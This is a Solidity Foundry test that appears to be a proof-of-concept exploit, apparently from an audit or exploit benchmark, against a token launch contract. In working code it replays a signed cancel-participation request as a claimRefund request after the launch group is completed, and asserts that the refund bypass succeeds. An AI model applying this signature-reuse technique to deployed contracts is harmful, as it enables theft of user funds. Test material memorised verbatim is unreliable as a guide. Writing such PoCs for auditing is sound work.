// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../src/Types.sol";
import "../src/Launch.sol";

contract Exploit_254_L09_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _attacker(ATTACKER);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _fundAttacker();
        _participate();

        CancelParticipationRequest memory cancelReq = _cancelRequest();
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        ClaimRefundRequest memory refundReq = ClaimRefundRequest({
            chainId: cancelReq.chainId,
            launchId: cancelReq.launchId,
            launchGroupId: cancelReq.launchGroupId,
            launchParticipationId: cancelReq.launchParticipationId,
            userId: cancelReq.userId,
            userAddress: cancelReq.userAddress,
            requestExpiresAt: cancelReq.requestExpiresAt
        });

        bytes memory data = abi.encodeWithSelector(Launch.claimRefund.selector, refundReq, cancelSig);
        vm.prank(ATTACKER);
        bool ok = _bypass("claimRefund with cancelParticipation signature", address(launch), data);
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(info.tokenAmount, 0, "tokens not consumed");
        assertEq(info.currencyAmount, 0, "currency not consumed");
    }

    function _fundAttacker() private {
        vm.prank(admin.addr);
        currency.transfer(ATTACKER, 2000 * 10 ** launch.tokenDecimals());
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: ATTACKER,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(ATTACKER);
        currency.approve(address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), req.tokenAmount));
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _cancelRequest() private view returns (CancelParticipationRequest memory) {
        return CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: ATTACKER,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
